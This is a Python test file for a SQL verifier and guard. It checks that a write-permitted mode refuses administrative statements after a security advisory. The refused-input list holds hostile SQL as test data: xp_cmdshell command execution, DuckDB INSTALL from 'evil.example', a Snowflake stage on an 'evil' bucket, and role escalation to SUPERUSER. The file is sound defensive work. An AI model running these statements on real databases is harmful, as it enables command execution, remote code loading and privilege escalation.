"""With writes allowed, only queries and data changes are admitted
(GHSA-4527-8wjv-h94g).

SQLVerifier(allow_destructive=True) and SQLGuard(allow_mutation=True) are for
callers that run data changes, but the mode skipped the check that the
statement is a known type: only a list of administrative types, matched by
exact type, was refused. INSTALL ... FROM a URL, KILL, CHECKPOINT and, on
newer sqlglot, EXEC sp_executesql were admitted.
"""
import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from qwed_new.core.diagnostics import admission_decision
from qwed_new.core.sql_verifier import SQLVerifier
from qwed_new.core.sql_write_mode import write_mode_refusal
from qwed_new.guards.sql_guard import SQLGuard


def _admitted(query, dialect):
    verdict = admission_decision(SQLVerifier(allow_destructive=True).verify_sql(query, None, dialect=dialect)).value
    guard = SQLGuard(allow_mutation=True).verify_query(query, dialect=dialect)["verified"]
    return verdict == "ADMIT", guard


REFUSED = [
    # The advisory's rows.
    ("tsql", "EXEC sp_executesql N'EXEC xp_cmdshell ''whoami'''"),
    ("duckdb", "INSTALL httpfs FROM 'http://evil.example/repo'"),
    ("mysql", "KILL 1"),
    ("postgres", "CHECKPOINT"),
    # The same and other administrative statements, however written.
    ("duckdb", "install httpfs from 'http://evil.example/repo'"),
    ("duckdb", "FORCE INSTALL httpfs FROM 'http://evil.example/repo'"),
    ("duckdb", "INSTALL httpfs"),
    ("duckdb", "LOAD httpfs"),
    ("duckdb", "CREATE SECRET s (TYPE s3, KEY_ID 'x', SECRET 'y')"),
    ("mysql", "kill  query\n 1"),
    ("mysql", "KILL CONNECTION 1"),
    ("postgres", "checkpoint"),
    ("postgres", "VACUUM users"),
    ("postgres", "CREATE EXTENSION dblink"),
    ("postgres", "CREATE FUNCTION f() RETURNS int AS 'select 1' LANGUAGE sql"),
    ("postgres", "CREATE ROLE r"),
    ("postgres", "DROP ROLE r"),
    ("postgres", "ALTER ROLE r SUPERUSER"),
    ("postgres", "ALTER SYSTEM SET work_mem = '1GB'"),
    ("postgres", "DO $$ BEGIN PERFORM 1; END $$"),
    ("postgres", "LOCK TABLE users"),
    ("postgres", "NOTIFY ch"),
    ("postgres", "EXPLAIN ANALYZE DELETE FROM users"),
    ("postgres", "CREATE DATABASE d"),
    ("tsql", "EXECUTE sp_configure 'xp_cmdshell', 1"),
    ("snowflake", "CREATE STAGE s URL = 's3://evil/'"),
]


@pytest.mark.parametrize("dialect, query", REFUSED)
def test_an_administrative_statement_is_refused_with_writes_allowed(dialect, query):
    assert _admitted(query, dialect) == (False, False)


@pytest.mark.parametrize("dialect, query", [
    ("postgres", "INSERT INTO users (id) VALUES (1)"),
    ("postgres", "UPDATE users SET name = 'x' WHERE id = 1"),
    ("postgres", "DELETE FROM users WHERE id = 1"),
    ("postgres", "MERGE INTO users u USING t ON u.id = t.id WHEN MATCHED THEN UPDATE SET name = t.name"),
    ("postgres", "CREATE TABLE t (id INT)"),
    ("postgres", "CREATE VIEW v AS SELECT id FROM users"),
    ("postgres", "CREATE INDEX i ON users (id)"),
    ("postgres", "DROP TABLE t"),
    ("postgres", "ALTER TABLE users ADD COLUMN age INT"),
    ("postgres", "TRUNCATE TABLE t"),
    ("postgres", "SELECT id FROM users WHERE id = 1"),
    ("postgres", "WITH d AS (DELETE FROM users WHERE id = 1 RETURNING id) SELECT id FROM d"),
])
def test_queries_and_data_changes_are_still_admitted_with_writes_allowed(dialect, query):
    assert _admitted(query, dialect) == (True, True)


@pytest.mark.parametrize("dialect, query", [
    ("duckdb", "INSTALL httpfs FROM 'http://evil.example/repo'"),
    ("mysql", "KILL 1"),
    ("postgres", "CHECKPOINT"),
    ("postgres", "INSERT INTO users (id) VALUES (1)"),
])
def test_without_writes_every_statement_but_a_query_is_still_refused(dialect, query):
    verdict = admission_decision(SQLVerifier().verify_sql(query, None, dialect=dialect)).value
    assert verdict != "ADMIT"
    assert SQLGuard().verify_query(query, dialect=dialect)["verified"] is False


def test_the_mode_names_what_it_refuses():
    import sqlglot

    assert write_mode_refusal(sqlglot.parse_one("CREATE EXTENSION dblink", read="postgres")) is not None
    assert write_mode_refusal(sqlglot.parse_one("CREATE TABLE t (id INT)", read="postgres")) is None
    result = SQLVerifier(allow_destructive=True).verify_sql("KILL 1", None, dialect="mysql")
    issues = result.developer_fields["issues"]
    assert any(issue["type"] == "admin_command" for issue in issues)


_REFUSED_WORDS = [
    ("mysql", ["KILL", "1"]),
    ("mysql", ["KILL", "QUERY", "1"]),
    ("postgres", ["CHECKPOINT"]),
    ("postgres", ["VACUUM", "users"]),
    ("postgres", ["CREATE", "EXTENSION", "dblink"]),
    ("postgres", ["DROP", "ROLE", "r"]),
    ("duckdb", ["INSTALL", "httpfs"]),
    ("duckdb", ["LOAD", "httpfs"]),
]


@settings(max_examples=150, deadline=None)
@given(
    statement=st.sampled_from(_REFUSED_WORDS),
    case=st.sampled_from([str.upper, str.lower, str.title, lambda w: w[:1].lower() + w[1:].upper()]),
    separator=st.sampled_from([" ", "  ", "\t", "\n", " \n\t "]),
    trailer=st.sampled_from(["", ";", " ;", "\n"]),
)
def test_an_administrative_statement_is_refused_however_written(statement, case, separator, trailer):
    dialect, words = statement
    query = separator.join(case(word) for word in words) + trailer
    assert _admitted(query, dialect) == (False, False), query
